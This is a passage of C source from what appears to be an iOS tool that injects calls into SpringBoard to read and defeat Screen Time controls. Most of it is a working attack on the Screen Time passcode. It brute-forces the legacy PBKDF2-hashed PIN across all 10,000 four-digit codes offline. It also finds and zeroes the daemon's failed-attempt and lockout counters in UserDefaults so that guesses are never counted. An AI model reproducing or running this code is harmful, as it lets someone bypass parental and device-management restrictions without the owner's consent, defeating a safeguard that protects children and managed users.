           out->appWebsiteActivity, activityAnswered,
           out->newPasscodeConfigured,
           out->communicationPolicy, out->communicationWhileLimited,
           out->shareAcrossDevices, out->communicationSafety,
           out->contentPrivacy);
    log_user("[SCREENTIME] %s\n", out->summary);
    return out->ok;
}

bool sb_screentime_probe_in_session(void)
{
    ScreenTimeSettingsState state;
    bool ok = sb_screentime_read_state_in_session(&state);
    log_user("[SCREENTIME] Probe done (read-only, nothing changed): %s\n",
             ok ? "daemon answered at least part of the read from "
                  "SpringBoard (see known=n/10 in the verdict line)"
                : "daemon did not answer any part of the read from "
                  "SpringBoard");
    return ok;
}

static uint64_t st_settings_client_started(void)
{
    st_dlopen_core();
    uint64_t settings = st_new_client("ScreenTimeSettingsServiceClient");
    if (settings && r_responds(settings, "startSynchronously"))
        r_msg2_main(settings, "startSynchronously", 0, 0, 0, 0);
    return settings;
}

// Verify the user's current passcode before any passcode change.
// Returns 1 verified, 0 wrong, -1 could not verify.
static int st_verify_pin(uint64_t settings, const char *pin,
                         char *errorOut, size_t errorOutLen)
{
    uint64_t pinStr = r_nsstr_retained(pin);
    if (!r_is_objc_ptr(pinStr)) {
        st_set_error(errorOut, errorOutLen, "could not build PIN string");
        return -1;
    }
    int ret = st_call_bool_error_ex(settings, "verifyPIN:error:", pinStr,
                                    true, errorOut, errorOutLen, false);
    r_release(pinStr);
    // Only a clean NO with no error is a wrong PIN. Any error --
    // lockout, not configured, entitlement, XPC drop -- means the
    // answer is unknown; reporting it as "does NOT match" sends the
    // user to retry during lockout and burn attempts. (If a wrong
    // PIN on 24A446 also sets an error, this reports unknown with
    // the domain/code shown, never a false mismatch.)
    // 24A446 binary: a wrong PIN returns NO *with* an NSError
    // (STErrorDomain, PINIncorrectError, attempt/timeout userInfo).
    // That is a mismatch, not unknown. Other errors (lockout,
    // not configured, XPC) stay unknown.
    if (ret == 0 && errorOut && errorOut[0]) {
        if (strstr(errorOut, "PINIncorrect") ||
            strstr(errorOut, "verify PIN incorrect") ||
            strstr(errorOut, "STErrorDomain"))
            return 0;
        return -1;
    }
    if (ret == 1 && errorOut && errorOut[0]) return -1;
    return ret;
}

static bool st_contains_ci(const char *haystack, const char *needle)
{
    if (!haystack || !needle || !needle[0]) return false;
    size_t needleLen = strlen(needle);
    for (const char *p = haystack; *p; p++) {
        size_t i = 0;
        while (i < needleLen && p[i]) {
            char a = p[i], b = needle[i];
            if (a >= 'A' && a <= 'Z') a = (char)(a - 'A' + 'a');
            if (b >= 'A' && b <= 'Z') b = (char)(b - 'A' + 'a');
            if (a != b) break;
            i++;
        }
        if (i == needleLen) return true;
    }
    return false;
}

// ------------------------------------------------------------------
// Phase 2: no-count auto passcode search.
//
// The daemon counts failed verifyPIN: attempts (PINAttemptStatus)
// and locks out after a limit, so the Phase 1 search spent one
// counted attempt per candidate. 24A446 binary facts used here
// (ScreenTimeSettingsFoundation in the dyld cache):
//   - Settings (incl. the management passcode record) live in a
//     CoreData store: ScreenTimeSettings.sqlite (+ -shared/-local
//     variants), entities ScreenTimeSettingsRecord / KeyBlobRecord /
//     KeyValueRecord / ListBlobRecord; the passcode key is
//     "managementPasscode" (KeyBlobID+DefaultValues).
//   - PIN attempts are tracked separately by
//     PINAuthenticationServer through PINAuthenticationAttemptsStoring,
//     implemented by UserDefaultsPINAuthenticationAttemptsStore:
//     the attempt counter / lockout state lives in a UserDefaults
//     domain and is loaded/stored around every validation.
// So the search below never trusts a bare verify loop:
//   1. Offline first: legacy hash+salt (SFRestrictionsPasscode-
//      Controller) matched locally with PBKDF2-HMAC-SHA1, 1000
//      iterations (the documented legacy Restrictions format).
//      Zero daemon calls when it matches.
//   2. Otherwise the attempts store is located, its counter /
//      lockout values are reset to zero, and the result is RE-READ
//      and verified clean BEFORE any verifyPIN: is spent. Then at
//      most one candidate is tried, the counter is reset (and
//      re-verified) after every mismatch, and the search stops if
//      a reset cannot be verified. If the counter store cannot be
//      found/reset at all, the search refuses to run instead of
//      burning attempts.
// A read-only CoreData probe (store location + schema into the
// diag log) runs once per search so an offline CoreData match can
// be added later from device evidence instead of guessing here.
// === st-phase2-begin ===

// --- Minimal SHA1 / HMAC-SHA1 / PBKDF2 (offline legacy match) ---
typedef struct {
    uint32_t h[5];
    uint64_t total;
    unsigned char blk[64];
    size_t blkLen;
} st_sha1_ctx;

static uint32_t st_rol32(uint32_t v, int n) { return (v << n) | (v >> (32 - n)); }

static void st_sha1_block(uint32_t h[5], const unsigned char *p)
{
    uint32_t w[80];
    for (int i = 0; i < 16; i++)
        w[i] = ((uint32_t)p[i * 4] << 24) | ((uint32_t)p[i * 4 + 1] << 16) |
               ((uint32_t)p[i * 4 + 2] << 8) | (uint32_t)p[i * 4 + 3];
    for (int i = 16; i < 80; i++)
        w[i] = st_rol32(w[i - 3] ^ w[i - 8] ^ w[i - 14] ^ w[i - 16], 1);
    uint32_t a = h[0], b = h[1], c = h[2], d = h[3], e = h[4];
    for (int i = 0; i < 80; i++) {
        uint32_t f, k;
        if (i < 20)      { f = (b & c) | (~b & d);          k = 0x5a827999; }
        else if (i < 40) { f = b ^ c ^ d;                   k = 0x6ed9eba1; }
        else if (i < 60) { f = (b & c) | (b & d) | (c & d); k = 0x8f1bbcdc; }
        else             { f = b ^ c ^ d;                   k = 0xca62c1d6; }
        uint32_t t = st_rol32(a, 5) + f + e + k + w[i];
        e = d; d = c; c = st_rol32(b, 30); b = a; a = t;
    }
    h[0] += a; h[1] += b; h[2] += c; h[3] += d; h[4] += e;
}

static void st_sha1_init(st_sha1_ctx *c)
{
    c->h[0] = 0x67452301; c->h[1] = 0xefcdab89; c->h[2] = 0x98badcfe;
    c->h[3] = 0x10325476; c->h[4] = 0xc3d2e1f0;
    c->total = 0; c->blkLen = 0;
}

static void st_sha1_update(st_sha1_ctx *c, const unsigned char *data,
                           size_t len)
{
    c->total += len;
    while (len) {
        size_t take = 64 - c->blkLen;
        if (take > len) take = len;
        memcpy(c->blk + c->blkLen, data, take);
        c->blkLen += take; data += take; len -= take;
        if (c->blkLen == 64) {
            st_sha1_block(c->h, c->blk);
            c->blkLen = 0;
        }
    }
}

static void st_sha1_final(st_sha1_ctx *c, unsigned char out[20])
{
    uint64_t bits = c->total * 8;
    unsigned char pad = 0x80;
    st_sha1_update(c, &pad, 1);
    // total already advanced by update(); pad with zeros until the
    // length field fits, tracking position via blkLen only.
    unsigned char zero = 0;
    while (c->blkLen != 56) st_sha1_update(c, &zero, 1);
    unsigned char lenb[8];
    for (int i = 0; i < 8; i++) lenb[i] = (unsigned char)(bits >> (56 - i * 8));
    // feed length without using update's total bookkeeping side path
    for (int i = 0; i < 8; i++) c->blk[c->blkLen++] = lenb[i];
    st_sha1_block(c->h, c->blk);
    for (int i = 0; i < 5; i++) {
        out[i * 4] = (unsigned char)(c->h[i] >> 24);
        out[i * 4 + 1] = (unsigned char)(c->h[i] >> 16);
        out[i * 4 + 2] = (unsigned char)(c->h[i] >> 8);
        out[i * 4 + 3] = (unsigned char)(c->h[i]);
    }
    memset(c, 0, sizeof(*c));
}

static void st_hmac_sha1(const unsigned char *key, size_t keyLen,
                         const unsigned char *msg, size_t msgLen,
                         unsigned char out[20])
{
    unsigned char k[64] = {0};
    if (keyLen > 64) {
        st_sha1_ctx c; st_sha1_init(&c);
        st_sha1_update(&c, key, keyLen);
        st_sha1_final(&c, k);
    } else {
        memcpy(k, key, keyLen);
    }
    unsigned char pad[64];
    st_sha1_ctx c;
    for (int i = 0; i < 64; i++) pad[i] = (unsigned char)(k[i] ^ 0x36);
    st_sha1_init(&c);
    st_sha1_update(&c, pad, 64);
    st_sha1_update(&c, msg, msgLen);
    unsigned char inner[20];
    st_sha1_final(&c, inner);
    for (int i = 0; i < 64; i++) pad[i] = (unsigned char)(k[i] ^ 0x5c);
    st_sha1_init(&c);
    st_sha1_update(&c, pad, 64);
    st_sha1_update(&c, inner, 20);
    st_sha1_final(&c, out);
    memset(k, 0, sizeof(k)); memset(pad, 0, sizeof(pad));
    memset(inner, 0, sizeof(inner));
}

static void st_pbkdf2_hmac_sha1(const unsigned char *pw, size_t pwLen,
                                const unsigned char *salt, size_t saltLen,
                                int iterations,
                                unsigned char *dk, size_t dkLen)
{
    uint32_t block = 1;
    size_t done = 0;
    while (done < dkLen) {
        unsigned char *msg = malloc(saltLen + 4);
        if (!msg) return;
        memcpy(msg, salt, saltLen);
        msg[saltLen] = (unsigned char)(block >> 24);
        msg[saltLen + 1] = (unsigned char)(block >> 16);
        msg[saltLen + 2] = (unsigned char)(block >> 8);
        msg[saltLen + 3] = (unsigned char)(block);
        unsigned char u[20], t[20];
        st_hmac_sha1(pw, pwLen, msg, saltLen + 4, u);
        free(msg);
        memcpy(t, u, 20);
        for (int i = 1; i < iterations; i++) {
            st_hmac_sha1(pw, pwLen, u, 20, u);
            for (int j = 0; j < 20; j++) t[j] ^= u[j];
        }
        size_t take = dkLen - done;
        if (take > 20) take = 20;
        memcpy(dk + done, t, take);
        done += take;
        block++;
        memset(u, 0, sizeof(u)); memset(t, 0, sizeof(t));
    }
}

static bool st_ct_equal(const unsigned char *a, const unsigned char *b,
                        size_t len)
{
    unsigned char diff = 0;
    for (size_t i = 0; i < len; i++) diff |= (unsigned char)(a[i] ^ b[i]);
    return diff == 0;
}

static size_t st_data_to_bytes_local(uint64_t dataObj, unsigned char *out,
                                     size_t outCap)
{
    if (!r_is_objc_ptr(dataObj) || !r_responds(dataObj, "length") ||
        !r_responds(dataObj, "bytes"))
        return 0;
    uint64_t len = r_msg2_main(dataObj, "length", 0, 0, 0, 0);
    uint64_t bytes = r_msg2_main(dataObj, "bytes", 0, 0, 0, 0);
    if (!len || len > outCap || !bytes) return 0;
    return remote_read(bytes, out, (size_t)len) ? (size_t)len : 0;
}

// Offline legacy match: read hash+salt from
// SFRestrictionsPasscodeController (the same getters the stored-
// passcode read uses) and brute-force 0000-9999 locally with
// PBKDF2-HMAC-SHA1 / 1000 iterations. Returns 1 found (foundOut set,
// triedOut = candidates tried), 0 = legacy material absent or no
// match. Makes NO daemon calls.
static int st_legacy_find_pin_offline(char *foundOut, size_t foundLen,
                                      int *triedOut)
{
    if (foundOut && foundLen) foundOut[0] = '\0';
    if (triedOut) *triedOut = 0;
    uint64_t path = r_alloc_str(
        "/System/Library/PrivateFrameworks/SettingsFoundation.framework/"
        "SettingsFoundation");
    if (path) {
        r_dlsym_call(R_TIMEOUT, "dlopen", path, 2 /* RTLD_NOW */,
                     0, 0, 0, 0, 0, 0);
        r_free(path);
    }
    uint64_t cls = r_class("SFRestrictionsPasscodeController");
    if (!r_is_objc_ptr(cls) ||
        !r_responds(cls, "hashForHashAndSaltLegacyRestrictions") ||
        !r_responds(cls, "saltForHashAndSaltLegacyRestrictions")) {
        printf("[SCREENTIME] diag: offline legacy: controller/getters "
               "unavailable\n");
        return 0;
    }
    uint64_t hashData = r_msg2_main(cls,
        "hashForHashAndSaltLegacyRestrictions", 0, 0, 0, 0);
    uint64_t saltData = r_msg2_main(cls,
        "saltForHashAndSaltLegacyRestrictions", 0, 0, 0, 0);
    unsigned char hash[256] = {0}, salt[256] = {0};
    size_t hashLen = st_data_to_bytes_local(hashData, hash, sizeof(hash));
    size_t saltLen = st_data_to_bytes_local(saltData, salt, sizeof(salt));
    if (!hashLen || !saltLen) {
        printf("[SCREENTIME] diag: offline legacy: hash/salt absent "
               "(hashLen=%zu saltLen=%zu); modern CoreData-only device "
               "expected\n", hashLen, saltLen);
        return 0;
    }
    printf("[SCREENTIME] diag: offline legacy: hash+salt present "
           "(hashLen=%zu saltLen=%zu); PBKDF2-HMAC-SHA1 x1000 local "
           "match, no daemon attempts\n", hashLen, saltLen);
    unsigned char dk[256];
    for (int i = 0; i < 10000; i++) {
        char candidate[8];
        snprintf(candidate, sizeof(candidate), "%04d", i);
        st_pbkdf2_hmac_sha1((const unsigned char *)candidate, 4,
                            salt, saltLen, 1000, dk, hashLen);
        bool match = st_ct_equal(dk, hash, hashLen);
        if (triedOut) *triedOut = i + 1;
        if (match) {
            if (foundOut && foundLen)
                snprintf(foundOut, foundLen, "%s", candidate);
            log_user("[SCREENTIME] Auto passcode search found current "
                     "passcode: %s after %d local tries (offline legacy "
                     "PBKDF2; no daemon attempts spent).\n",
                     candidate, i + 1);
            memset(candidate, 0, sizeof(candidate));
            memset(dk, 0, sizeof(dk));
            memset(hash, 0, sizeof(hash)); memset(salt, 0, sizeof(salt));
            return 1;
        }
        memset(candidate, 0, sizeof(candidate));
        if (((i + 1) % 2000) == 0)
            printf("[SCREENTIME] diag: offline legacy progress "
                   "%d/10000\n", i + 1);
    }
    memset(dk, 0, sizeof(dk));
    memset(hash, 0, sizeof(hash)); memset(salt, 0, sizeof(salt));
    printf("[SCREENTIME] diag: offline legacy: all 10000 checked, no "
           "match (hash absent/stale or algorithm differs)\n");
    return 0;
}

// --- PIN attempts UserDefaults store: locate + reset + verify ---
static const char *st_attempt_domains[] = {
    "com.apple.ScreenTimeSettingsAgent",
    "com.apple.ScreenTimeSettingsFoundation",
    "group.com.apple.ScreenTime",
    "com.apple.ScreenTimeAgent",
};
#define ST_MAX_ATTEMPT_PAIRS 32
static char st_attempt_pair_domain[ST_MAX_ATTEMPT_PAIRS][64];
static char st_attempt_pair_key[ST_MAX_ATTEMPT_PAIRS][128];
static int st_attempt_pair_count = 0;

static bool st_is_kind(uint64_t obj, const char *className)
{
    if (!r_is_objc_ptr(obj)) return false;
    uint64_t cls = r_class(className);
    if (!r_is_objc_ptr(cls) || !r_responds(obj, "isKindOfClass:"))
        return false;
    return (r_msg2_main(obj, "isKindOfClass:", cls, 0, 0, 0) & 1) != 0;
}

static bool st_attempt_key_match(const char *key)
{
    if (!key || !key[0]) return false;
    if (st_contains_ci(key, "attempt") ||
        st_contains_ci(key, "lockout") ||
        st_contains_ci(key, "lock-out"))
        return true;
    bool pinish = st_contains_ci(key, "pin") ||
                  st_contains_ci(key, "passcode");
    if (pinish && (st_contains_ci(key, "count") ||
                   st_contains_ci(key, "fail") ||
                   st_contains_ci(key, "timeout") ||
                   st_contains_ci(key, "status") ||
                   st_contains_ci(key, "remaining") ||
                   st_contains_ci(key, "retry")))
        return true;
    if (st_contains_ci(key, "consecutive") &&
        st_contains_ci(key, "fail"))
        return true;
    return false;
}

// Decode an NSData attempts payload (JSON first, then keyed archive).
// Returns retained decoded object (dict/array) or 0; *fmtOut: 1 JSON,
// 2 keyed archive.
static uint64_t st_decode_attempt_data(uint64_t dataObj, int *fmtOut)
{
    if (fmtOut) *fmtOut = 0;
    uint64_t jsonCls = r_class("NSJSONSerialization");
    if (r_is_objc_ptr(jsonCls) &&
        r_responds(jsonCls, "JSONObjectWithData:options:error:")) {
        uint64_t slot = st_err_slot();
        uint64_t obj = r_msg2_main(jsonCls,
            "JSONObjectWithData:options:error:", dataObj, 0, slot, 0);
        st_err_free(slot);
        if (r_is_objc_ptr(obj) &&
            (st_is_kind(obj, "NSDictionary") ||
             st_is_kind(obj, "NSArray"))) {
            if (fmtOut) *fmtOut = 1;
            return r_msg2_main(obj, "retain", 0, 0, 0, 0);
        }
    }
    uint64_t archCls = r_class("NSKeyedUnarchiver");
    if (r_is_objc_ptr(archCls) &&
        r_responds(archCls, "unarchiveObjectWithData:")) {
        uint64_t obj = r_msg2_main(archCls, "unarchiveObjectWithData:",
                                   dataObj, 0, 0, 0);
        if (r_is_objc_ptr(obj) &&
            (st_is_kind(obj, "NSDictionary") ||
             st_is_kind(obj, "NSArray"))) {
            if (fmtOut) *fmtOut = 2;
            return r_msg2_main(obj, "retain", 0, 0, 0, 0);
        }
    }
    return 0;
}

static uint64_t st_encode_attempt_data(uint64_t obj, int fmt)
{
    if (fmt == 1) {
        uint64_t jsonCls = r_class("NSJSONSerialization");
        if (!r_is_objc_ptr(jsonCls) ||
            !r_responds(jsonCls, "dataWithJSONObject:options:error:"))
            return 0;
        uint64_t slot = st_err_slot();
        uint64_t data = r_msg2_main(jsonCls,
            "dataWithJSONObject:options:error:", obj, 0, slot, 0);
        st_err_free(slot);
        return r_is_objc_ptr(data)
            ? r_msg2_main(data, "retain", 0, 0, 0, 0) : 0;
    }
    uint64_t archCls = r_class("NSKeyedArchiver");
    if (!r_is_objc_ptr(archCls) ||
        !r_responds(archCls, "archivedDataWithRootObject:requiringSecureCoding:error:"))
        return 0;
    uint64_t slot = st_err_slot();
    uint64_t data = r_msg2_main(archCls,
        "archivedDataWithRootObject:requiringSecureCoding:error:",
        obj, 1, slot, 0);
    st_err_free(slot);
    return r_is_objc_ptr(data)
        ? r_msg2_main(data, "retain", 0, 0, 0, 0) : 0;
}

// Build a sanitized copy of an attempts value inside a matched
// subtree. Returns a retained replacement, (uint64_t)-1 = remove the
// key (NSDate values), or 0 = unsupported format (*unsupportedOut).
static uint64_t st_sanitize_attempt_value(uint64_t val, bool *unsupportedOut)
{
    if (unsupportedOut) *unsupportedOut = false;
    if (!r_is_objc_ptr(val)) { if (unsupportedOut) *unsupportedOut = true; return 0; }
    uint64_t numCls = r_class("NSNumber");
    if (st_is_kind(val, "NSNumber") && r_is_objc_ptr(numCls)) {
        uint64_t n = r_msg2_main(numCls, "numberWithLongLong:", 0, 0, 0, 0);
        return r_is_objc_ptr(n) ? r_msg2_main(n, "retain", 0, 0, 0, 0) : 0;
    }
    if (st_is_kind(val, "NSDate")) return (uint64_t)-1; // caller removes key
    if (st_is_kind(val, "NSString")) return r_nsstr_retained("0");
    if (st_is_kind(val, "NSDictionary")) {
        uint64_t copy = r_msg2_main(val, "mutableCopy", 0, 0, 0, 0);
        if (!r_is_objc_ptr(copy)) return 0;
        uint64_t keys = r_msg2_main(copy, "allKeys", 0, 0, 0, 0);
        uint64_t n = sbis_count_of(keys, "count");
        for (uint64_t i = 0; i < n; i++) {
            uint64_t kobj = r_msg2_main(keys, "objectAtIndex:", i, 0, 0, 0);
            if (!r_is_objc_ptr(kobj)) continue;
            char kbuf[128] = {0};
            r_read_nsstring(kobj, kbuf, sizeof(kbuf));
            uint64_t child = sbis_dict_get(copy, kbuf);
            // Inside a matched subtree every child is sanitized, not
            // just attempt-named ones: the counter may be "count" or
            // "failures" nested under an attempts dict.
            bool unsup = false;
            uint64_t nv = st_sanitize_attempt_value(child, &unsup);
            if (unsup || (!nv && nv != (uint64_t)-1)) {
                if (unsupportedOut) *unsupportedOut = true;
                r_msg2(copy, "release", 0, 0, 0, 0);
                return 0;
            }
            if (nv == (uint64_t)-1) {
                sbis_dict_set(copy, kbuf, 0);
            } else {
                sbis_dict_set(copy, kbuf, nv);
                r_msg2(nv, "release", 0, 0, 0, 0);
            }
        }
        return copy;
    }
    if (st_is_kind(val, "NSArray")) {
        uint64_t copy = r_msg2_main(val, "mutableCopy", 0, 0, 0, 0);
        if (!r_is_objc_ptr(copy)) return 0;
        uint64_t n = sbis_count_of(copy, "count");
        uint64_t zero = r_is_objc_ptr(numCls)
            ? r_msg2_main(numCls, "numberWithLongLong:", 0, 0, 0, 0) : 0;
        for (uint64_t i = 0; i < n; i++) {
            uint64_t elem = r_msg2_main(copy, "objectAtIndex:", i, 0, 0, 0);
            if (!r_is_objc_ptr(elem)) continue;
            bool unsup = false;
            uint64_t nv = st_sanitize_attempt_value(elem, &unsup);
            if (unsup || (!nv && nv != (uint64_t)-1)) {
                if (unsupportedOut) *unsupportedOut = true;
                r_msg2(copy, "release", 0, 0, 0, 0);
                return 0;
            }
            uint64_t repl = (nv == (uint64_t)-1) ? zero : nv;
            if (r_is_objc_ptr(repl))
                r_msg2_main(copy, "replaceObjectAtIndex:withObject:",
                            i, repl, 0, 0);
            if (nv != (uint64_t)-1 && r_is_objc_ptr(nv))
                r_msg2(nv, "release", 0, 0, 0, 0);
        }
        return copy;
    }
    if (st_is_kind(val, "NSData")) {
        int fmt = 0;
        uint64_t decoded = st_decode_attempt_data(val, &fmt);
        if (!r_is_objc_ptr(decoded)) {
            if (unsupportedOut) *unsupportedOut = true;
            return 0;
        }
        bool unsup = false;
        uint64_t san = st_sanitize_attempt_value(decoded, &unsup);
        r_msg2(decoded, "release", 0, 0, 0, 0);
        if (unsup || !r_is_objc_ptr(san) || san == (uint64_t)-1) {
            if (unsupportedOut) *unsupportedOut = true;
            if (r_is_objc_ptr(san)) r_msg2(san, "release", 0, 0, 0, 0);
            return 0;
        }
        uint64_t enc = st_encode_attempt_data(san, fmt);
        r_msg2(san, "release", 0, 0, 0, 0);
        if (!r_is_objc_ptr(enc)) {
            if (unsupportedOut) *unsupportedOut = true;
            return 0;
        }
        return enc;
    }
    if (unsupportedOut) *unsupportedOut = true;
    return 0;
}

// Is this value, inside a matched attempts subtree, zeroed/clean?
static bool st_attempt_value_clean(uint64_t val, bool insideMatched)
{
    if (!r_is_objc_ptr(val)) return true;
    if (st_is_kind(val, "NSNumber")) {
        return (int64_t)r_msg2_main(val, "longLongValue", 0, 0, 0, 0) == 0;
    }
    if (st_is_kind(val, "NSDate")) {
        uint64_t bits = r_msg2_main(val,
            "timeIntervalSinceReferenceDate:", 0, 0, 0, 0);
        double d;
        memcpy(&d, &bits, sizeof(d));
        return d <= 1.0; // epoch or any past lockout instant is clean
    }
    if (st_is_kind(val, "NSString")) return true;
    if (st_is_kind(val, "NSDictionary")) {
        uint64_t keys = r_msg2_main(val, "allKeys", 0, 0, 0, 0);
        uint64_t n = sbis_count_of(keys, "count");
        for (uint64_t i = 0; i < n; i++) {
            uint64_t kobj = r_msg2_main(keys, "objectAtIndex:", i, 0, 0, 0);
            if (!r_is_objc_ptr(kobj)) continue;
            char kbuf[128] = {0};
            r_read_nsstring(kobj, kbuf, sizeof(kbuf));
            bool childMatched = insideMatched ||
                                st_attempt_key_match(kbuf);
            if (!childMatched) continue;
            uint64_t child = sbis_dict_get(val, kbuf);
            if (!st_attempt_value_clean(child, true)) return false;
        }
        return true;
    }
    if (st_is_kind(val, "NSArray")) {
        uint64_t n = sbis_count_of(val, "count");
        for (uint64_t i = 0; i < n; i++) {
            uint64_t elem = r_msg2_main(val, "objectAtIndex:", i, 0, 0, 0);
            if (!st_attempt_value_clean(elem, insideMatched)) return false;
        }
        return true;
    }
    if (st_is_kind(val, "NSData")) {
        int fmt = 0;
        uint64_t decoded = st_decode_attempt_data(val, &fmt);
        if (!r_is_objc_ptr(decoded)) return false;
        bool ok = st_attempt_value_clean(decoded, true);
        r_msg2(decoded, "release", 0, 0, 0, 0);
        return ok;
    }
    return !insideMatched;
}

static uint64_t st_userdefaults_for_domain(const char *domain)
{
    uint64_t cls = r_class("NSUserDefaults");
    if (!r_is_objc_ptr(cls)) return 0;
    uint64_t allocObj = r_msg2_main(cls, "alloc", 0, 0, 0, 0);
    if (!r_is_objc_ptr(allocObj)) return 0;
    uint64_t suite = r_nsstr_retained(domain);
    if (!r_is_objc_ptr(suite)) return 0;
    uint64_t ud = r_msg2_main(allocObj, "initWithSuiteName:", suite,
                              0, 0, 0);
    r_msg2(suite, "release", 0, 0, 0, 0);
    return r_is_objc_ptr(ud) ? ud : 0;
}

// Full scan: find attempt-ish keys in every candidate domain, reset
// them, synchronize, then re-read with a FRESH defaults object and
// verify clean. Records touched (domain,key) pairs for the fast
// per-try reset. Returns 1 = reset verified, 0 = no attempt keys
// found anywhere, -1 = found but could not reset/verify.
static int st_attempts_scan_and_clean(char *detailOut, size_t detailLen)
{
    if (detailOut && detailLen) detailOut[0] = '\0';
    st_attempt_pair_count = 0;
    int touchedKeys = 0, touchedDomains = 0;
    bool unsupported = false, verifyFail = false;
    int diagLines = 0;
    for (size_t d = 0; d < sizeof(st_attempt_domains) /
                            sizeof(st_attempt_domains[0]); d++) {
        const char *domain = st_attempt_domains[d];
        uint64_t ud = st_userdefaults_for_domain(domain);
        if (!ud) {
            printf("[SCREENTIME] diag: attempts scan: no defaults "
                   "for %s\n", domain);
            continue;
        }
        uint64_t repr = r_msg2_main(ud, "dictionaryRepresentation",
                                    0, 0, 0, 0);
        if (!r_is_objc_ptr(repr)) {
            printf("[SCREENTIME] diag: attempts scan: domain %s "
                   "unreadable\n", domain);
            r_msg2(ud, "release", 0, 0, 0, 0);
            continue;
        }
        uint64_t keys = r_msg2_main(repr, "allKeys", 0, 0, 0, 0);
        uint64_t n = sbis_count_of(keys, "count");
        printf("[SCREENTIME] diag: attempts scan: domain %s keys=%llu\n",
               domain, (unsigned long long)n);
        bool domainTouched = false;
        for (uint64_t i = 0; i < n; i++) {
            uint64_t kobj = r_msg2_main(keys, "objectAtIndex:", i, 0, 0, 0);
            if (!r_is_objc_ptr(kobj)) continue;
            char kbuf[128] = {0}, cbuf[96] = {0};
            r_read_nsstring(kobj, kbuf, sizeof(kbuf));
            if (!st_attempt_key_match(kbuf)) continue;
            uint64_t val = r_msg2_main(repr, "objectForKey:", kobj, 0, 0, 0);
            sbis_class_name(val, cbuf, sizeof(cbuf));
            if (diagLines < 64) {
                printf("[SCREENTIME] diag: attempts key %s :: %s (%s)\n",
                       domain, kbuf, cbuf[0] ? cbuf : "?");
                diagLines++;
            }
            if (st_attempt_pair_count < ST_MAX_ATTEMPT_PAIRS) {
                snprintf(st_attempt_pair_domain[st_attempt_pair_count],
                         sizeof(st_attempt_pair_domain[0]), "%s", domain);
                snprintf(st_attempt_pair_key[st_attempt_pair_count],
                         sizeof(st_attempt_pair_key[0]), "%s", kbuf);
                st_attempt_pair_count++;
            }
            bool unsup = false;
            uint64_t nv = r_is_objc_ptr(val)
                ? st_sanitize_attempt_value(val, &unsup) : (uint64_t)-1;
            if (unsup || (!nv && nv != (uint64_t)-1)) {
                unsupported = true;
                printf("[SCREENTIME] diag: attempts key %s :: %s "
                       "unsupported value format\n", domain, kbuf);
                continue;
            }
            if (nv == (uint64_t)-1) {
                r_msg2_main(ud, "removeObjectForKey:", kobj, 0, 0, 0);
            } else {
                r_msg2_main(ud, "setObject:forKey:", nv, kobj, 0, 0);
                r_msg2(nv, "release", 0, 0, 0, 0);
            }
            domainTouched = true;
            touchedKeys++;
        }
        if (domainTouched) {
            touchedDomains++;
            r_msg2_main(ud, "synchronize", 0, 0, 0, 0);
            // Verify with a fresh defaults object for this domain.
            uint64_t ud2 = st_userdefaults_for_domain(domain);
            if (!ud2) {
                verifyFail = true;
            } else {
                for (int p = 0; p < st_attempt_pair_count; p++) {
                    if (strcmp(st_attempt_pair_domain[p], domain) != 0)
                        continue;
                    uint64_t key = r_nsstr_retained(
                        st_attempt_pair_key[p]);
                    if (!r_is_objc_ptr(key)) continue;
                    uint64_t v2 = r_msg2_main(ud2, "objectForKey:", key,
                                              0, 0, 0);
                    r_msg2(key, "release", 0, 0, 0, 0);
                    if (r_is_objc_ptr(v2) &&
                        !st_attempt_value_clean(v2, true)) {
                        verifyFail = true;
                        printf("[SCREENTIME] diag: attempts verify: "
                               "%s :: %s still not clean after reset\n",
                               domain, st_attempt_pair_key[p]);
                    }
                }
                r_msg2(ud2, "release", 0, 0, 0, 0);
            }
        }
        r_msg2(ud, "release", 0, 0, 0, 0);
    }
    if (detailOut && detailLen)
        snprintf(detailOut, detailLen,
                 "attempts reset: domains=%d keys=%d unsupported=%s "
                 "verifyFail=%s",
                 touchedDomains, touchedKeys,
                 unsupported ? "yes" : "no", verifyFail ? "yes" : "no");
    log_user("[SCREENTIME] PIN attempt counter reset scan: %s\n",
             detailOut && detailLen && detailOut[0] ? detailOut :
             "no attempt keys found in any candidate domain");
    if (st_attempt_pair_count == 0 && touchedKeys == 0) return 0;
    if (unsupported || verifyFail) return -1;
    return 1;
}

// Fast reset between tries: only the (domain,key) pairs the scan
// found. Returns 1 = all pairs absent-or-clean after re-cleaning.
static int st_attempts_clean_known(void)
{
    if (st_attempt_pair_count == 0) return -1;
    for (size_t d = 0; d < sizeof(st_attempt_domains) /
                            sizeof(st_attempt_domains[0]); d++) {
        const char *domain = st_attempt_domains[d];
        bool havePair = false;
        for (int p = 0; p < st_attempt_pair_count; p++)
            if (strcmp(st_attempt_pair_domain[p], domain) == 0)
                havePair = true;
        if (!havePair) continue;
        uint64_t ud = st_userdefaults_for_domain(domain);
        if (!ud) return -1;
        bool anySet = false, bad = false;
        for (int p = 0; p < st_attempt_pair_count; p++) {
            if (strcmp(st_attempt_pair_domain[p], domain) != 0) continue;
            uint64_t key = r_nsstr_retained(st_attempt_pair_key[p]);
            if (!r_is_objc_ptr(key)) { bad = true; continue; }
            uint64_t val = r_msg2_main(ud, "objectForKey:", key, 0, 0, 0);
            if (r_is_objc_ptr(val) &&
                !st_attempt_value_clean(val, true)) {
                bool unsup = false;
                uint64_t nv = st_sanitize_attempt_value(val, &unsup);
                if (unsup || (!nv && nv != (uint64_t)-1)) {
                    bad = true;
                } else if (nv == (uint64_t)-1) {
                    r_msg2_main(ud, "removeObjectForKey:", key, 0, 0, 0);
                    anySet = true;
                } else {
                    r_msg2_main(ud, "setObject:forKey:", nv, key, 0, 0);
                    r_msg2(nv, "release", 0, 0, 0, 0);
                    anySet = true;
                }
            }
            r_msg2(key, "release", 0, 0, 0, 0);
        }
        if (anySet) r_msg2_main(ud, "synchronize", 0, 0, 0, 0);
        if (!bad) {
            for (int p = 0; p < st_attempt_pair_count; p++) {
                if (strcmp(st_attempt_pair_domain[p], domain) != 0)
                    continue;
                uint64_t key = r_nsstr_retained(st_attempt_pair_key[p]);
                if (!r_is_objc_ptr(key)) { bad = true; continue; }
                uint64_t v2 = r_msg2_main(ud, "objectForKey:", key,
                                          0, 0, 0);
                r_msg2(key, "release", 0, 0, 0, 0);
                if (r_is_objc_ptr(v2) &&
                    !st_attempt_value_clean(v2, true))
                    bad = true;
            }
        }
        r_msg2(ud, "release", 0, 0, 0, 0);
        if (bad) return -1;
    }
    return 1;
}

// --- Read-only CoreData store probe (diag log only) ---
static uint64_t st_list_dir(uint64_t fm, const char *dir)
